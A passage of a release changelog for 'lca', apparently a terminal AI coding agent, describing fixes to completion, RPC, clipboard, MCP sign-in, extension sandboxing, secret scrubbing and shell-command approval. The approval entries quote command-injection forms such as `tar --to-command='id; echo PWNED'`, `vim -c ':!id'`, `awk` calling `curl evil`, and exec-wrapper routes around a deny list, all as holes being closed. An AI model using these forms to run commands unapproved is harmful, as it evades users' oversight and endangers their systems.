  the wrapped rows is 268 bytes with a `\n` at offset 56. Gaps 2-5 of #398
  (cumulative login history, expand-during-confirm, credential provenance, lazy
  themed text) remain open.
- **`@` completion reaches the file a query names, even beside a wide directory**
  (gh #502). The fuzzy walk capped itself on `out.len() > 200` - the number of
  **matches** found - so a wide shallow directory at the root spent the whole
  budget on scattered-letter hits and the walk never descended to the nested file.
  The issue's repro is exact: a tree of `src/main.rs`, `README.md` and a populated
  `~/.lca/private/` answered `@mai` with `mcp`/`openai-compatible`/
  `compaction-default` and never `main.rs`, while bare `@` *did* list it - so the
  matcher was right and the walk order was wrong. The budget now bounds **work**
  (2,000 visited entries, 256 directories, and at most 200 from any one directory)
  rather than discovery, which is what the fix needed to be: the cap limits what
  the walker looks at, not which candidates it is allowed to find. The walk is also
  **breadth-first with each level sorted**, so a nested file competes with its
  siblings instead of with everything the filesystem listed first. That second half
  matters as much as the first: the old walk was depth-first in `read_dir` order,
  which made the bug intermittent across machines, and the sorted queue is what
  turns it into a reproducible result. The scorer is untouched - reaching the
  candidate was the fix, and re-tuning ranking at the same time would have made the
  result unattributable.
- **`!vim`, `!git add -p` and `!… | less` no longer hang** (gh #407). Every `!`/`!!`
  command went through `spawn_direct`, which pipes all three stdio for a worker
  thread to drain - so a fullscreen program either refused outright (`vim: output
  is not to a terminal`) or blocked waiting for keystrokes that never arrived.
  Both failure shapes are a **hang**, and the worst kind: the interface is still
  drawing, so there is nothing to tell you whether the command is slow or wedged.
  `!` now detects the commands that need a terminal and hands it over - the
  interface stops, the child runs with inherited stdio, the interface restarts and
  re-renders, and a card records the exit code. Detection is a short explicit list
  (editors, pagers, fullscreen TUIs, REPLs, the prompting `git` subcommands,
  `docker`/`kubectl` with an explicit TTY flag) plus a pipe-tail check, matching
  pi's `isInteractiveCommand` shape, and it deliberately errs towards staying
  piped: `grep vim notes.md` is a search, not an editor, and `less notes.md | head`
  ends in `head` so its output is captured. `!i <command>` forces the handoff for
  anything the list does not know, which is the escape from every gap in it. The
  re-render reuses `$EDITOR`'s stop/run/start rather than growing a second one -
  and a live pane proved the point: the first version of the marker strip used
  `trim_start_matches('!')`, which ate the `i` as well, so `!i vim` ran as
  `i vim` and failed with 127. Inside a handed-over command `Ctrl+C` reaches the
  command, which is correct; a child that ignores signals is killed from another
  shell, and that limit is documented rather than papered over.
- **macOS screenshot paths resolve across the name and folder variants it has used**
  (gh #405). `Screen Shot … at …`, `Screenshot … at …`, `Screenshot … …` (no `at`),
  the `Screen Recording` forms, and the French `Capture d'écran` stem all resolve, in
  either Unicode normalisation; a localised Desktop (`Bureau`, `Schreibtisch`,
  `Escritorio`) is searched, and `~/Pictures` is a *fallback* after every Desktop
  spelling so it never shadows a real Desktop file. A path matching no screenshot
  shape is never reinterpreted, and a miss lists the locations tried instead of
  suggesting a file that does not exist.

- **A truncated escape sequence no longer reaches the terminal** (gh #405). The
  renderer parses the whole accumulated string, so a chunk boundary slicing
  `\x1b[38;5` / `;196m` or a multi-byte character was already safe — but an escape
  that never completed (a truncated CSI at end of stream, a lone `ESC`, an
  unterminated OSC) was emitted as literal characters, i.e. raw control bytes on the
  user's screen. Such a tail is now dropped, bounded to a 4 KiB look-back. Complete
  sequences, including OSC 8 links, still render untouched.

- **A prompt-cache miss now names what caused it** (gh #402). With
  `cache.miss_notices` on, the notice used to say only "*N* tokens re-billed"; a user
  watching the footer's `CH%` fall had no way to learn that a skill had matched or
  that their project instructions had changed. The notice now says which - a skill
  matched, instructions changed, an extension rewrote cached context, the cache
  expired while idle, or you switched models - read from the signals the measurement
  already records (`CacheMiss`'s own `idle_ms`/`model_changed` and the log's
  `cache-boundary-narrowed` event plus the `[skill instructions]` /
  `[instructions changed]` markers), never re-derived. It shows **once per cause**
  rather than once per turn, so a real divergence is one fact instead of a repeating
  nag, while a *different* cause re-arms it. A model switch is worded as counted real
  cost, not as a fault, since FR-CACHE-2 makes it deliberate; a miss nothing explains
  says `cause unknown` instead of guessing. The numbers still come from the same
  scan `/session` totals, so the transcript and the footer cannot tell two stories.

- **A compaction that happens while you are in the session now says so** (gh
  #496). `apply_turn_event` mapped `CompactionStarted | CompactionEnded` to `{}` -
  explicitly a no-op, on the reasoning that they are reconstruction events for
  headless/rpc "rendered elsewhere". But the live path is exactly where a user is
  when a threshold or overflow compaction fires: the transcript they are reading
  has just been summarized underneath them and nothing indicated it, so they
  learned about it on the next `/resume` if ever. The end event now appends
  `[compaction] summarised (reason)` at its chronological position, and a failed
  compaction reads `[compaction] failed (reason) - the context is unchanged`
  rather than looking identical to a success - a user whose compaction failed and
  saw a neutral marker has been told the opposite of the truth about their
  context. `CompactionStarted` stays a no-op: the separator already shows
  `Compacting (reason)` (#388 gap 2), and a second live indicator in the
  scrollback would be a spinner where a record belongs. The marker names the
  event but not the content: `CompactionEnded` carries no summary, and giving
  `lca-ui` a session-store seam to fetch text the user sees again on replay is a
  dependency bought for cosmetics. The replay path is untouched and now has the
  test it never had - the 4-record ordering fixture the issue cites existed only
  as a manual check. One compaction is one marker however many end events arrive,
  and a second compaction still gets its own.
- **Quitting the interface tells you how to come back** (gh #403 gap 2). Only
  leaving fullscreen used to name the session (gh #82); any other exit left no
  answer to "how do I get back to this?". Every exit now prints
  `resume with: lca --resume <id>` once the session has been written — and only
  then: a piped or headless run gains zero bytes, a launch-and-quit session (gh
  #122, which records nothing) stays silent, and a session kept outside `~/.lca`
  is named by path with shell quoting so the line pastes cleanly. The command
  string comes from one formatter shared with the fullscreen hint, so the two
  cannot drift; the quoting round-trips through a real `sh -c`.

- **Copying goes through the clipboard backend that was already linked, not a
  helper process per copy** (gh #406). `arboard` is a direct `lca-cli`
  dependency and was already doing the *image* read, while the *text* write
  spawned `pbcopy` / `clip` / `wl-copy` / `xclip` / `xsel` on every copy. On a
  machine with none of the five — most Linux boxes have at best the last two, and
  containers have none — a copy silently degraded to OSC 52, which many terminals
  block, even though a working in-process backend was in the same binary. The
  helper ladder is deleted: one `arboard` write, then OSC 52, then an honest
  failure, which is the same order it always claimed. Two things came out of it
  besides the speed: **a failed in-process write now falls through** rather than
  stopping — `arboard` errors when there is no display, which is exactly the SSH
  and container case where OSC 52 should take over — and **a clipboard read is
  bounded and off the key thread**. That second one was a live hazard on the half
  that already used `arboard`: `Clipboard::new()` and `get_image` ran inline on the
  render thread, so a hung X11 selection owner froze the whole interface with no
  way out. Both are now a 500 ms bound on a helper thread. `/paste` also gained
  the text half (pi's ladder is image then text): a clipboard holding only text
  inserts that text instead of answering "the clipboard holds no image".
- **`--mode rpc` no longer loses a turn when a command arrives mid-turn** (gh
  #489). The loop drove its turn with `run.take()` inside a `tokio::select!`
  branch future, and `select!` rebuilds every branch future on each iteration — so
  a stdin line arriving while a turn was streaming made the select drop the future
  holding the taken run, and `turn_state`, which had moved into that same future,
  died with it. All four promises the docs make broke at once: `prompt` answered
  `"started"` for a run that never called the provider, `follow_up` and `shutdown`
  had no run end to hang their queues off, and every later `prompt` on that session
  was a silent no-op. Measured on the shipped happy-path script: one turn lost in
  40 idle, **6 in 40 (15%) under load**, and 100% when a second line was written at
  any non-zero delay. The future is now a pinned local the select polls in place
  (`run.as_mut()`), cleared only by the arm that observed completion — so a command
  arriving mid-turn costs a poll, never a turn. Six rows in `e2e_rpc.rs` pin the
  four promises and both flanking cases; all six fail on the old code. The two rows
  quarantined under gh #195 ("turn-ends dropped under load") were this same bug —
  they are un-quarantined and green.

- **The extension authoring guide teaches a route that exists, and its example
  builds** (gh #439). It told authors to run `wkg get lca:ext@0.6.0 --format wit
  --output wit/`, and **nothing serves that package** — no registry is named
  anywhere in the repository, and the release pipeline publishes built
  *components* to `ghcr.io/misaalanshori/lca/<name>`, never the WIT package. An
  author following the guide hit a 404 at the first step. It now documents the
  path that works — vendor `wit/` from a checkout at the tag you target — and says
  the three things that decide which copy to take: the package line names the ABI
  line (`0.6`) and patches do not move it, `wit/` is the whole contract with
  `deps/lca-host/` included, and **a release tag's `wit/` is a snapshot that can
  lag the line** (the `v0.6.0` tag predates the `lca:host/net` import, so a
  copied `with:` block from the current line is refused as an unused remapping).
  The guide's example code was also wrong in four ways that each stop a build —
  `schema`/`execute` where the worlds export `get-schema`/`run`, `ToolResult::text`
  where it is a plain record, a missing `with:` map, and a `bindings` module that
  does not resolve. Every command and the whole example are now run from a
  scratch directory and pasted in the report, including the guest building for
  `wasm32-wasip2` from the vendored `wit/` and registering in a real host.
  Publishing the package itself is **not** done: `wkg publish` needs a registry
  namespace matching the package identity (`lca:ext` → repository `lca/ext`) and
  this project publishes under `misaalanshori/lca/<name>`; that is tracked, and
  the guide says so instead of pointing at a server.
- **Running `lca` from your home directory no longer reads your own config as a
  project's** (gh #481). From `$HOME`, `<cwd>/.lca/config.toml` and
  `~/.lca/config.toml` are the same file, so a documented user setting
  (`trust.default_project`) was classified as a project override — and FR-CFG-7
  correctly refuses that in a project file, which made a valid user config a fatal
  startup error. The two paths are now compared **canonically**, and when they name
  the same file there is no separate project layer: the setting loads, takes
  effect, and `lca config` / `/settings` attribute it to the user file. A *real*
  project file is still refused with the same message, so FR-PERM-9 is untouched.
  Two more paths with the same root cause came out of the sweep and are fixed too:
  the `/settings` picker no longer offers to rewrite your own keys as project
  overrides, and `mcp list` no longer loads your servers twice and label them
  `project`.

- **An audit test now enforces that every extension declares the environment it
  reads** (gh #484, follow-up to #461). A WASM component is instantiated with an
  empty `WasiCtx`, so `std::env::var` inside it answers `NotPresent` unless the
  manifest lists the name under `[capabilities.env]`. #461 found `openai-compatible`
  reading eight variables and declaring none; the audit that found it named four more
  manifests, and auditing by hand is how that issue came to exist — so the guard is
  now a test over **every** `extensions/*/extension.toml`, comparing each crate's
  literal env reads against its manifest and failing with the provider and the
  missing name. It catches the fifth instance on the day it is written. The four
  named manifests (`anthropic`, `antigravity`, `llama`, `openrouter`) turned out to
  be **deliberately** native-only: their reads sit under
  `#[cfg(not(target_arch = "wasm32"))]`, so the sandboxed build never executes them,
  and granting `env` would forward a secret the guest has no code to read. Their
  pages now say so — `anthropic`'s had gone stale ("that grant waits on #170", which
  landed two cycles ago) — and an artifact-level check confirms the sandboxed
  builds contain none of the secret variable names, while `openai-compatible`'s
  contains all eight it declares.

- **`/mcp` → Sign in no longer kills the whole session** (gh #476). Selecting *Sign
  in* on a remote server died deterministically — no UI, session gone — with
  `Cannot start a runtime from within a runtime` from the capability layer.
  `Capabilities::drive` read the ambient runtime handle and called `block_on` on it,
  which is legal from a worker thread and **panics** from inside a runtime *poll*;
  `Handle::try_current()` succeeds in both cases, so the old code could not tell them
  apart and documented the gap as an assumption ("every current caller is inside a
  blocking region") that a TUI callback breaks — `main` holds `Runtime::block_on` on a
  multi-threaded runtime, so every UI closure runs inside that poll. The fix is at the
  seam rather than in the caller, because `oauth_flow_net_request` is not special:
  `net_request`, the response-body readers and the `process` spawn path all drive
  through the same function. `tokio::task::block_in_place` re-enters a blocking region
  on a multi-threaded runtime, after which `block_on` is legal — tokio's own documented
  pairing — and it keeps the work on the **ambient** runtime, so a connection's
  background task is not orphaned. A current-thread runtime can neither do that nor
  block from inside its poll, so that case is refused by name instead of unwinding.

- **A pty read waits for output instead of spinning on it, and a fast-exiting
  program no longer loses what it printed** (gh #477). Two defects shared one
  site, which is why one CI failure looked like a flake. The **busy-spin**: the
  host answered "nothing yet" with an empty chunk, so a caller looping until
  end-of-stream re-called with no wait — measured at **614,104 read calls in a
  second** on this box, all but a handful of them empty. On a loaded runner that
  stole the core from the very program whose output was being awaited. The
  **readiness race**: the loop treated the first end-of-stream as final, but a
  pty master reports its end on terms of its own — the child exiting does not
  mean the bytes it wrote have been drained, which is exactly the `exit 0 ` with
  no output that macOS CI saw. The host now waits on the master (a readiness
  window, not a delay) and answers "the session ended" only on the brief's rule:
  **child exit plus a drained buffer**, with a short grace window for a tail that
  is still arriving. That drops the spin to **126 calls/second** — a ~4,900×
  reduction — and the failing row now passes six times out of six on a box under
  load 14. Nothing about the pty contract changed: `read` still returns `None`
  when the session ended, which was always the promise; the host was simply
  answering it from one syscall's point of view.
- **Tool annotations decode in the spelling everyone actually sends** (gh #454).
  `ToolAnnotations` derived `Deserialize` with no rename, so serde expected
  `read_only_hint` while every real payload says `readOnlyHint` — the MCP spelling,
  and the spelling a WIT guest puts in `extras["annotations"]`. A camelCase payload
  decoded to **all-`None`** without an error: the hints were dropped, not rejected.
  That is why an earlier measurement saw "hints arrive" while nothing arrived, and
  why the permission modal never showed them. The type now emits camelCase (the
  interop spelling) and accepts camelCase or the older snake_case, so a guest
  written against the previous documentation keeps working. An unknown key is
  ignored rather than fatal, deliberately: a hint is display metadata the permission
  layer never decides on, so a hint MCP adds later cannot break a peer. The new rows
  all **start from JSON text** — the previous ones built the struct in Rust, which
  is why a decode bug survived them.

- **A provider declaring `[capabilities.net-local]` now works as a built-in, not
  just as a `.wasm`** (gh #456). The native provider path assembled its capability
  grants as a partial literal and let `..Default::default()` absorb the rest, so
  it silently dropped `net_local` *and* `net_declared` while the WASM host copied
  both. #294 had just given `openai-compatible` exactly that grant for its
  `ollama`/`lmstudio` presets, so the native build's local-endpoint discovery was
  broken — the worse half of the #170 class, because a capability went *missing*
  rather than a feature. Both paths now call one constructor,
  `Manifest::capability_grants`, whose exhaustive literal makes a new grant field
  a compile error instead of a silent omission in one of two places; a
  field-by-field parity row over a manifest that populates every capability guards
  the behaviour. Two consequences worth knowing: a loopback endpoint no longer
  raises the redundant second consent prompt (the manifest already declared the
  reach and the user approved it at install), and a consent-first provider that
  ships `hosts = []` on purpose no longer risks "no network capability declared"
  on its first request.
- **The `openai-compatible` provider now declares the environment it reads, so the
  sandboxed build can see it** (gh #461, follow-up to gh #170). A WASM component is
  instantiated with an empty `WasiCtx`, so `std::env::var` inside it answers
  `NotPresent`; the host forwards only the names a manifest lists under
  `[capabilities.env]`. This provider read eight of them — the base URL, both key
  names, the model, the context window, and two behaviour switches — and declared
  none, so the `.wasm` build behaved as if nothing were configured while the
  compiled-in one read the host environment directly. That divergence is what the
  deleted `openai_ad_hoc_host()` workaround (gh #157) had been papering over: with
  it gone, `OPENAI_API_KEY` set and granted still produced *"no API key is
  configured"* from the guest. The eight names are now declared, the install consent
  names each one, and a row asserts the declared set is **exactly** the literals the
  crate reads — so a future broad grant shows up as a diff, not as a consent screen
  nobody reads. One limitation is documented rather than discovered: a named
  profile's key comes from the `provider-presets.toml` resource at run time, so under
  the sandbox it resolves from the stored credential instead (the native build still
  reads it).

- **Launching from `$HOME` no longer warns that every installed extension is a
  broken project extension** (gh #463). The project-extension directory is
  `<cwd>/.lca/extensions` and the data home is `~/.lca/extensions`; from `$HOME`
  they are the same place, so the scan read the install tree — whose components are
  named `sha256-<digest>.wasm`, never `component.wasm` — and printed
  `warning: skipping project extension ...: no component.wasm` for every globally
  installed extension, then loaded it successfully. Wrong twice. The scan is
  now skipped when the two directories are the same place, compared **canonically**
  (a symlinked `$HOME`, macOS's `/var` → `/private/var`, and Windows's `\\?\`
  prefix all defeat a string compare — the third cycle in a row for that class). The
  same confusion on the project-trust prompt is closed with it: from `$HOME`, the
  installed extensions no longer make the TUI offer "Trust this project folder?". A
  **genuine** project extension missing its component still warns, and a row pins
  that so the diagnostic cannot be disabled by accident.

- **A flag whose value is a program — or a shell string — now reviews instead of
  auto-approving** (gh #458). The same class gh #347 closed for evaluator flags and
  gh #365 closed for positional program text, reached another way. `vim -c ':!id' f`,
  `vim '+!id' f`, `ex -c '!id' f`, `ed f` and `tar xf a.tar --to-command=id` all ran
  with no prompt in a trusted folder. Archive flags are refused as a measured set:
  `--to-command` (whose value is shell-interpreted — `--to-command='id; echo PWNED'`
  runs both), `-I`/`--use-compress-program`, `-F`/`--info-script`,
  `--new-volume-script`, `--rsh-command`, and `--checkpoint-action=exec=` — five
  flags where the issue named one. An editor's `-c` is a command language
  (`:!`, `:r !`, `:g//!`, `:python`, `:terminal`), not a set, so the form reviews
  wholesale, `+cmd` included (it is the same hole — measured). `ed` reviews
  structurally: its whole language arrives on stdin. Ordinary use is untouched —
  `vim file.txt`, `vim -S script.vim`, `tar xf a.tar`, `tar czf b.tgz dir`,
  `tar xf a.tar -C out` all still auto-approve, and interactive editing through
  `$EDITOR` never reaches the analyzer. A refusal names the reviewable form
  (`-S` with a script file in the project), and a row asserts that advice is not
  itself a bypass.

- **OAuth discovery's last-resort fallback works, so a server with no RFC 9728
  document can still sign in** (gh #467). `origin_of` split a URL with
  `splitn(4, '/')` and rejected the second piece — the empty string *between the two
  slashes of `//`*, empty for every well-formed URL — so it could never succeed. It
  is the third step of discovery: configured metadata document, then the challenge's
  `resource_metadata` pointer, then the MCP server's own origin as its own issuer. So
  every server whose IdP advertises no RFC 9728 metadata, with no
  `authServerMetadataUrl` configured, got `cannot take the origin of …` instead of a
  sign-in. It now parses (scheme, then the authority cut at the path/query/fragment,
  userinfo stripped, IPv6 brackets kept), and the fallback branch has its own row —
  the branch nothing covered, which is how a function that cannot succeed survived.
  The cross-host sign-in row no longer depends on which discovery step happens to win
  on a given OS.

- **A silent MCP server that fails the handshake no longer hangs on `connecting`**
  (gh #459). `lca mcp list`, `/mcp`, and the startup wait all reported `connecting`
  until the 10-second budget expired and then still reported `connecting`, with the
  server's actual error never shown. The cause was the good kind of irony: the
  failure path wraps the error with the child's stderr tail so a chatty crash
  explains itself, and that tail read **blocked** on a live child whose stderr pipe
  was empty — no EOF, no data — so the path that exists to surface an error hung
  before it could surface one, and the worker never landed a row. The tail read is
  now non-blocking (`O_NONBLOCK` on Unix, `PeekNamedPipe` on Windows, both already
  in the tree for the pty capability): a live child with nothing to say returns
  immediately, a closed pipe still drains to the end, and a partial line still comes
  back. The ABI's `read-stderr` import keeps its blocking semantics — an extension
  asking for output must still wait for it — so the bounded read is a second path,
  not a quiet change under the first. A row still `connecting` after the budget now
  says so ("did not answer within Ns") instead of leaving a bare label that can
  outlive every deadline. The chatty-crash case is unchanged and still reports its
  tail - and now reliably: a child that has **exited** is drained to EOF (safe,
  because it will close its pipe), so a dying server's last stderr write is no
  longer lost to the race between the write and the read (measured through
  `lca mcp list`: 2 of 5 runs lost it before, 8 of 8 keep it after).
- **The footer's `tok/s` reading is a measurement again, not a report on the
  interface thread's scheduling** (gh #464). A live Antigravity session printed
  `5263158 tok/s`: `↓30` output tokens over a span of 5.7 microseconds. The meter
  opened its `Instant` window in `Chat::on_turn_event` — the interface thread — and
  that thread drains a bounded channel in a burst, so a finished response's deltas
  all arrived within microseconds of each other. Meanwhile hidden reasoning tokens
  were counted in the numerator and their generation time was not in the
  denominator. Both are fixed at the root: `lca-core` stamps each provider call's
  generation span (first delta to last, text *and* reasoning, tool runs excluded by
  construction because a tool runs between calls) where the stream is consumed, and
  carries it on that call's `Usage` as `extras["generation_us"]`; the interface sums
  the stamps and divides, holding no clock of its own. A physically impossible
  reading now renders **nothing** rather than a wrong number — clamping to a
  believable ceiling would still be a lie — while a turn that measured nothing
  leaves the previous reading standing. Token counting is untouched.

- **Switching tabs no longer cancels the running turn** (gh #462). #209
  promised that a turn keeps generating when you switch away — its tab item
  pulses, and an unread marker appears when it settles — but the shipped
  implementation refused every tab move mid-turn instead, so a 30–120 s
  `cargo test` held the whole interface hostage. A turn now belongs to the
  **tab** that started it: `begin_turn` pins the owner, each tab carries its
  own live transcript, steering queue, separator, meter, and session totals,
  and the visible tab's copies are swapped in and out on a switch
  (`mem::swap`, so a switch moves pointers rather than copying a
  conversation). A background turn's deltas therefore land in its own
  transcript and its spend lands on its own session — neither leaks into the
  tab you are reading. Three narrower rules came out of making that safe, and
  each is pinned: `Ctrl+C` cancels only the turn of the tab you can see (a
  keystroke that silently kills invisible work is how twenty minutes of a
  test run disappears); **closing** a tab whose own turn is running refuses,
  because the stream would land in a removed row; and **opening** a tab
  mid-turn refuses, because minting a session rewrites the host's
  current-session cell, which the running turn worker reads — a switch can be
  deferred to settle, a creation cannot. Tab moves are otherwise free, and
  the tab bar finally shows the `◌` and `•` markers #209 asked for.

### Added
- **The reference `ui` extension carries a plan-mode badge**, the first slice of
  gh #409 and the proof that the extension-held-HUD pattern works over the regions
  that already exist (gh #409). `ui-example` now holds plan mode as its own state
  and renders `plan 2/5` as a single segment in `status-line`; `p` in the panel
  toggles it. **No ABI change** — no new region, no new widget kind, no WIT edit —
  which is the point of taking the badge first: the todo widget and the subagent
  fleet capsules can now follow the same route, and the dedicated dock region the
  issue labels `abi-0.7-breakage` stays undecided. Two details the slice
  established. The host **pulls** `render(region)` once per frame, so a badge
  needs no push at all and `ui-example` calls `request-redraw()` nowhere — a
  notification per update is the per-frame-redraw bug (#389) waiting to happen.
  And `footer`/`status-line` are **display-only** by contract (their rows pack
  native and other extensions' statuses, so a cell cannot name one owner), which
  means a badge cannot own a key: the toggle lives in the `panel`, the region the
  extension already receives input in, and the badge renders that state. The
  visible cue is in the words rather than the role colour, so a plain theme still
  reads `plan` (NFR-28). Verified in a real pane: `plan | ui-example ok` appears
  when toggled on, disappears when toggled off, and renders unchanged under
  `LCA_THEME=plain`.
- **`/persona` sets a model, thinking level, tool loadout, and instructions in one
  command** (gh #412). A persona is a named bundle under `[personas.<name>]` in the
  config, so gear-shifting from "planning with read-only tools at high reasoning" to
  "fast local model, no tools" stops costing four commands and a pasted paragraph.
  `/persona` with no argument lists every persona with what it carries; `/persona
  <name>` validates the **whole** bundle against the running session — the model is
  offered, *that model* accepts that thinking level, every tool is registered — and
  applies only if all of it holds. **A persona that fails any check applies
  nothing**, not even the fields that would have worked: a half-applied persona
  leaves you believing you are in one you are not in. Applying writes through the
  same paths `/model` and `/thinking` use, so the footer, the thinking border ramp,
  and the per-model overrides stay in sync with no second state to keep in step. A
  project file's persona replaces a same-named user persona wholesale — a bundle,
  not mergeable fields — and an untrusted project's personas never load at all
  (FR-PERM-9), since a persona names a model, a loadout, and instructions and is
  exactly the config-driven switch an untrusted file must not have. Instructions
  ride as an attributed **conversational** message, never a `System` one (gh #299:
  a trailing `System` message mutates the root prompt and busts the cache). The
  word *preset* stays reserved for provider endpoint entries, so this is `/persona`
  and `[personas]` everywhere.

### Fixed
- **The `/bug` bundle is scrubbed before it is written, and you review it first**
  (gh #411 gaps 3 and 2). `/bug`'s trust foundation was that the credential
  *store* never enters the bundle — but a key **pasted into the chat** sat in
  `session.jsonl` raw, and that bundle is made to be shared, so "no secrets" meant
  "no *stored* secrets". `/bug` now stages a scrubbed **copy**, shows you what is
  in it, and writes the zip only when you confirm. Secret-shaped strings become
  `<redacted>`: API keys, GitHub/Slack/AWS/Google token prefixes, bearer tokens,
  JWTs, OAuth `code=`/`access_token=` values, and any long opaque value beside a
  word like `api_key`, `secret`, `token`, or `authorization`. The surrounding
  sentence, roles, timestamps and tool names survive, so the bundle still debugs.
  The inspection lists the staged path, every file with its size, and how many
  matches of which kind were scrubbed — counts and kinds, never the values, not
  even shortened — because a silent scrub leaves you unable to judge whether it
  caught the thing you were worried about. `/bug` errs toward scrubbing: a false
  redaction costs a maintainer one round-trip, a missed one leaks a credential.
  `[n]`/`Escape` discards the staged copy entirely, and **your own session log is
  never touched** — the bundle is a copy, so the transcript you resume from still
  has everything. A staging or write failure is loud and removes the staging
  directory rather than shipping a half-scrubbed bundle. The credential store is
  still never read (gh #57's decoy row passes unchanged).
- **Key hints name the key you actually bound** (gh #410). `key_text(action)` was
  documented as producing hints that "cannot lie when the interface is rebound" and
  built a fresh **default** keybinding manager on every call. All fourteen hint
  sites used it, so rebinding `app.tools.expand` to `ctrl+e` left every truncation
  hint, the jump pill, the reasoning readout, the startup line and the mouse
  tooltips printing `ctrl+o` — while the key itself no longer worked: the label lied
  in exactly the situation the comment promised it could not. Hints now resolve from
  the interface's **live** manager, which is threaded to each site rather than
  rebuilt per frame (no new I/O; the #389 lesson). The free helper is gone, not
  deprecated: `default_key_text` is named for what it is and nothing in the UI uses
  it, and the one hint formatter *requires* a manager so the 15th call site cannot
  quietly reintroduce the shape. Formatting follows pi: the key in `dim`, the
  description in `muted`, multiple bindings `/`-joined, a chord keeping its `+`
  parts, and `option` for `alt` on macOS. An action the user unbound renders **no**
  hint rather than a blank key press. `/reload` repaints every hint on the next
  frame — including the startup line, which was previously baked as pre-rendered
  text and needed to become a live entry to follow a rebind. The transcript's render
  cache key was the width alone, which was unsound once a hint's text depended on
  the binding, so cached frames now carry an epoch bumped on rebind.

### Added
- **The real-terminal harness can wait for readiness instead of guessing at it**
  (gh #447). `main` had been red on most pushes since batch-13, and the shape was
  one class rather than five bugs: a row asked the pane one question and treated
  the answer as complete. `wait_for(head)` returns the frame the head was painted
  in, so a row asserting a *second* glyph read two moments as one
  (`e2e_picker_scroll`'s `╭`, `e2e_tree_navigator`'s pair of connectors,
  `e2e_color`'s separator); and `[session in` is painted by the first render,
  which says nothing about the input thread, so a scenario typed in that gap was
  lost with no trace to poll for (`e2e_slash_output`, `e2e_model_consent`'s
  0.82 s failure). Three primitives in `tests/common/readiness.rs` close both
  classes once: **`wait_until_painted`/`wait_settled_for`** capture until two
  consecutive frames are identical and assert on that frame; **`wait_for_input_ready`**
  types a unique probe, waits for it to be echoed through the live input path, and
  erases it so it never becomes the scenario; **`retry_once`** promotes the
  `conformance_diff.rs` house pattern so adopters stop re-writing it. None of them
  changes what a row asserts — a row that still fails on a settled frame is a real
  failure and keeps failing, and every primitive has a negative row in
  `harness_contract.rs` (a fake that never settles must fail with both frames, not
  hang; a `stty -echo` pane must fail with a message naming what a lost scenario
  means). The settle heuristic's ceiling is documented and pinned: a pause longer
  than the poll interval looks settled, which is why rows anchor on a needle where
  they can. `an_oauth_flow_host_does_not_survive_into_tool_traffic` needed the
  fix in kind rather than a longer window: it sampled the flow-scoped host set
  every 5 ms from outside the flow, so a fast runner could finish the sign-in
  before the first tick and the row failed while the product was correct — it now
  reads the set from the browser opener, which runs synchronously inside
  `sign_in_flow`, so the observation cannot miss.
- **An extension can serve a web interface, and the host owns the socket**
  (gh #363). Every network capability so far pointed outward; there was no way
  for an extension to *answer* a browser. A manifest can now declare
  `[capabilities.serve-http]`, and the host mounts that extension at
  `http://127.0.0.1:<port>/<session-id>/<extension-name>/` on one loopback
  listener shared by every extension that asked. The extension never binds a
  socket or holds a port: the host reads the request and calls the extension's
  handler, with the path prefix already stripped so `index.html` and
  `./style.css` work wherever it is mounted. Loopback is not private, so the
  token is mandatory rather than optional — any local program can reach the
  port, any web page you have open can POST to it, and a hostile name can
  resolve to `127.0.0.1` through DNS rebinding. A request without the token, or
  with a `Host` header that is not the listener's own, is refused before the
  extension is called. The token is generated per session, compared in constant
  time, and never logged: it is shown once in the session's notice, which names
  the port actually bound. A port in use moves to the next one, and no free port
  means the feature reports unavailable while the session carries on — the agent
  never fails to start because a web view could not listen. WebSocket bridging,
  a dedicated-port mode, and a root dashboard are deliberately not in this
  release.
- **Sandboxed extensions can read the environment variables they declare**
  (gh #170). A WASM extension started with an empty environment, so an extension
  that fell back to an API-key variable worked when compiled in and broke as a
  `.wasm` — which is why one provider needed a hardcoded workaround. A manifest
  can now declare `[capabilities.env] keys = ["SOME_KEY"]`, and the host puts
  exactly those variables into the extension's sandbox when it starts it. Exact
  names only: a wildcard would make the install screen say nothing, and the names
  are the whole point of the approval. A declared variable the host does not have
  is absent rather than empty (an empty key that looks present is how a provider
  sends a blank credential), a declared name the user did not approve is absent
  too, and the ambient environment is never forwarded — not even `PATH`. The
  value is a secret the extension was given, so it never reaches the session log,
  an export, or `ext info`; only the names do.
- **A trusted folder no longer auto-approves inline program text** (gh #365). A
  trusted folder means trusting the code *in* it, so a command that runs a
  program string typed on the command line should ask — an earlier fix closed
  that for evaluator flags (`python3 -c`, `node -e`), but several tools carry the
  same code as a plain argument instead: `awk 'BEGIN{system("curl evil")}'`,
  `gawk`/`mawk`/`nawk`, `osascript -e`, `irb -e`. Those now ask. A program that
  arrives as a **file in the folder** stays on the trust fast path
  (`awk -f scripts/run.awk`), and ordinary `sed` edits are untouched — only
  `sed`'s `e` flag, which re-runs the substitution result as a command, asks,
  because refusing `sed` wholesale would train people to approve without
  reading. The same review turned up a sharper hole: a denied program behind an
  exec wrapper (`timeout 5 curl …`, `busybox wget …`) auto-approved because the
  wrapper was the program and the denied name was just an argument. That is
  closed too. Editor command flags (`vim -c`) and `tar --to-command` are named as
  still open rather than implied fixed.
- **Preset declarations are load-bearing** (gh #294). Two provider presets
  pointed at a local server and could not list their models: the manifest
  reached only the internet host, and a loopback address is refused outright
  rather than consented to later, so choosing `Ollama` or `LM Studio` failed
  before it started. The manifest now carries the narrowest possible local
  grant — `localhost` and `127.0.0.1`, no address block and no network
  wildcard. Separately, a preset's `supports_reasoning` declaration was parsed
  and ignored: the request consulted a single setting fixed at startup rather
  than the preset the chosen model routes to, so the one preset that declares
  reasoning support never used it and every other preset silently inherited
  whatever the environment said. The preset now decides, and a preset that
  declares nothing stays off. Discovery failing still lets a user sign in and
  fall back to the preset's curated model list, never a blocked login.
- **Approval prompts name a tool's own hints** (gh #303). A tool can declare
  what it does — `read-only`, `destructive`, `open-world` — and the permission
  modal now shows them where the decision is made: a `shell` call's prompt reads
  `echo hi (in /work) (destructive, open-world)`. The hints are display only. A
  hint never approves or denies anything, and denying a hinted action still
  denies it. Two gaps are named rather than papered over: an MCP tool call is not
  individually consented (so it has no modal for a hint to appear in), and a
  guest that sends its hints as camelCase JSON in `extras` gets them silently
  dropped, because that decode expects snake_case.
- **Approval prompts show what a tool says about itself** (gh #303). A tool can
  declare hints — `read-only`, `destructive`, `open-world` — and the permission
  prompt is meant to show them, so approving an MCP call tells you when the
  server has called its own tool destructive. But the prompt object that every
  capability engine holds implemented only the plain path, so the hints were
  silently dropped on the route almost everything takes and the user saw a bare
  action. It now forwards the hints as well; the decision is still the prompt's
